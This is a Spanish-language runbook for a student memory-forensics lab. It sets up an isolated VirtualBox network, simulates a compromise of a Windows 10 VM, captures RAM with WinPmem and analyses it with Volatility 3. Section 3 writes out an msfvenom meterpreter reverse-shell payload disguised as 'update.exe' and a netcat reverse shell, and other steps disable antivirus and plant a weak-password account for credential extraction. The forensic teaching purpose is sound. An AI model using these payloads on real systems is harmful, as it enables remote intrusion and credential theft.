# Persona A — Entorno y adquisición (runbook)

Hipervisor disponible en esta máquina: **VirtualBox** (`C:\Program Files\Oracle\VirtualBox`). No hay VMware instalado, así que en vez de `.vmem` usaremos **WinPmem** dentro del guest para generar un `.raw` (es el formato más directo para Volatility 3, independiente del hipervisor).

## 0. Checklist de hoy (martes 24/11)
- [ ] Red host-only creada
- [ ] VM Windows 10 instalada, usuario de prueba creado
- [ ] Snapshot "limpio" tomado
- [ ] VM Kali (o script local) lista para generar el reverse shell
- [ ] Ataque simulado y sesión activa
- [ ] RAM capturada (.raw) + SHA-256 calculado
- [ ] Snapshot "comprometido" tomado
- [ ] `windows.info` ejecutado y validado
- [ ] Volcado + hash + notas entregados a B y C esta noche

## 1. Red aislada (host-only)
1. VirtualBox → **Herramientas → Network Manager → Host-only Networks** → crear una red (ej. `vboxnet0`, `192.168.56.1/24`, DHCP activado).
2. VM Windows 10 → Configuración → Red → Adaptador 1 = **Adaptador solo-anfitrión**, seleccionar esa red. Sin NAT, sin carpetas compartidas, portapapeles compartido desactivado.
3. Si usas Kali como atacante, mismo adaptador host-only. Anota las IPs reales que asigne el DHCP (ej. Windows `192.168.56.20`, Kali `192.168.56.10`).

## 2. VM Windows 10 (víctima)
- Recursos sugeridos: 4 GB RAM (dump manejable), 2 vCPU, 40 GB disco.
- Para que `malfind`/`netscan` tengan algo que ver, conviene bajar un poco las defensas (es un laboratorio cerrado, sin red externa):
  - Seguridad de Windows → Protección antivirus y contra amenazas → desactivar protección en tiempo real.
- Crear el usuario de prueba con contraseña débil (PowerShell como admin):
  ```powershell
  net user victima Password1 /add
  net localgroup Users victima /add
  ```
  Inicia sesión interactiva con `victima` al menos una vez antes de capturar la RAM, para que haya hash NTLM y credenciales en LSA que C pueda extraer.
- **Snapshot "limpio"** antes de cualquier simulación de ataque.

## 3. Simular el ataque
Objetivo: dejar una sesión remota activa en el momento de la captura, para que B vea el proceso + conexión y, si quieres, código inyectado con `malfind`.

**Opción Metasploit (desde Kali, en la red host-only):**
```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.56.10 LPORT=4444 -f exe -o update.exe
msfconsole -q -x "use exploit/multi/handler; set payload windows/x64/meterpreter/reverse_tcp; set LHOST 192.168.56.10; set LPORT 4444; run"
```
Transfiere `update.exe` a la VM Windows (por un servidor http temporal en Kali, `python3 -m http.server 8000`, dentro de la red aislada) y ejecútalo como `victima`. Confirma que se abre la sesión meterpreter. Opcional pero recomendable: `migrate <PID de notepad.exe>` para tener un proceso legítimo con código inyectado, ideal para que B lo detecte con `malfind`.

**Opción más simple (netcat), si prefieres no montar Metasploit:**
```bash
# Kali: escucha
nc -lvnp 4444
# Windows (ya con nc.exe disponible en la VM): conecta
nc.exe 192.168.56.10 4444 -e cmd.exe
```
Esto da una shell de comandos simple; es suficiente para `netscan`/`pslist`, aunque no deja código inyectado tan claro para `malfind`.

**Durante el ataque anota:** hora exacta, IP:puerto del atacante, nombre/PID del proceso del payload, usuario usado. Esto es lo que B y C necesitarán para interpretar sus salidas y lo que tú necesitas para la hipótesis del informe.

Mantén la sesión abierta mientras capturas la RAM (el siguiente paso).

## 4. Captura de la RAM
Con la sesión del atacante todavía activa, dentro de la VM Windows (como administrador):

**WinPmem (recomendado):**
```powershell
.\winpmem_mini_x64_rc2.exe C:\memoria.raw
```
Descarga: https://github.com/Velocidex/WinPmem/releases (el repo pide ejecutarlo en la VM, no en el host).

**Alternativa — DumpIt:** doble clic en `DumpIt.exe` dentro de la VM, genera un `.raw`/`.dmp` en la misma carpeta.

Copia `memoria.raw` fuera de la VM (carpeta compartida solo para la copia, o sirviéndolo por http dentro de la red host-only) — evita reactivar el adaptador NAT para no romper el aislamiento.

Tras la captura: **Snapshot "comprometido"**.

## 5. Hash y cadena de custodia
```powershell
Get-FileHash .\memoria.raw -Algorithm SHA256 | Tee-Object sha256.txt
(Get-Item .\memoria.raw).Length
```
Documenta en `cadena_custodia.md`:

| Campo | Valor |
|---|---|
| Fecha/hora de captura | |
| Operador | Persona A |
| Herramienta y versión | WinPmem x.x |
| Archivo | memoria.raw |
| Tamaño (bytes) | |
| SHA-256 | |
| Ubicación de las copias | |

Cuando entregues copias a B y C, que cada uno vuelva a calcular el SHA-256 y confirme que coincide antes de trabajar sobre su copia.

## 6. Instalar y validar con Volatility 3
En el host (necesita internet la primera vez, para los símbolos):
```powershell
pip install volatility3
vol -f memoria.raw windows.info | Tee-Object windows_info.txt
```
Guarda la salida y una captura de pantalla. Comprueba que aparecen: `Is64Bit`, `NtMajorVersion`/`NtMinorVersion`/`NtBuildLab`, `SystemTime`, `KernelBase` — esto confirma que la imagen es válida y de qué build de Windows es, dato que necesitas para el informe.

## 7. Qué entregar a B y C esta noche (martes)
- `memoria.raw` + `sha256.txt`
- `windows_info.txt` + captura
- IP:puerto del atacante, PID/nombre del proceso del payload, usuario de prueba y contraseña
- Horas: inicio del ataque, inicio/fin de la captura

## 8. Esqueleto para tu sección del informe
1. **Introducción** — qué se investiga y por qué (equipo Windows comprometido, sesión remota activa).
2. **Hipótesis** — enunciado del escenario (coincide con el de la ficha del profesor).
3. **Entorno** — VirtualBox, red host-only aislada, specs de la VM, usuario de prueba.
4. **Simulación del ataque** — herramienta usada, IP/puerto, hora, qué se hizo (sin profundizar en exploit-dev, solo lo necesario para reproducir el escenario del laboratorio).
5. **Adquisición y cadena de custodia** — herramienta (WinPmem), comando exacto, SHA-256, tabla de custodia.
6. **Cómo interpretar un volcado en crudo** — explica brevemente qué es un `.raw` (imagen física de la RAM, sin sistema de archivos, estructuras del kernel reconstruidas por Volatility vía símbolos de depuración), y el resultado/interpretación de `windows.info`.

## 9. Guion exposición (~2,5 min, 0:00–2:30)
- Contexto y objetivo (20 s)
- Entorno: VM aislada, specs (30 s)
- Hipótesis (20 s)
- Cómo se lee un volcado en crudo + qué confirmó `windows.info` (60 s)
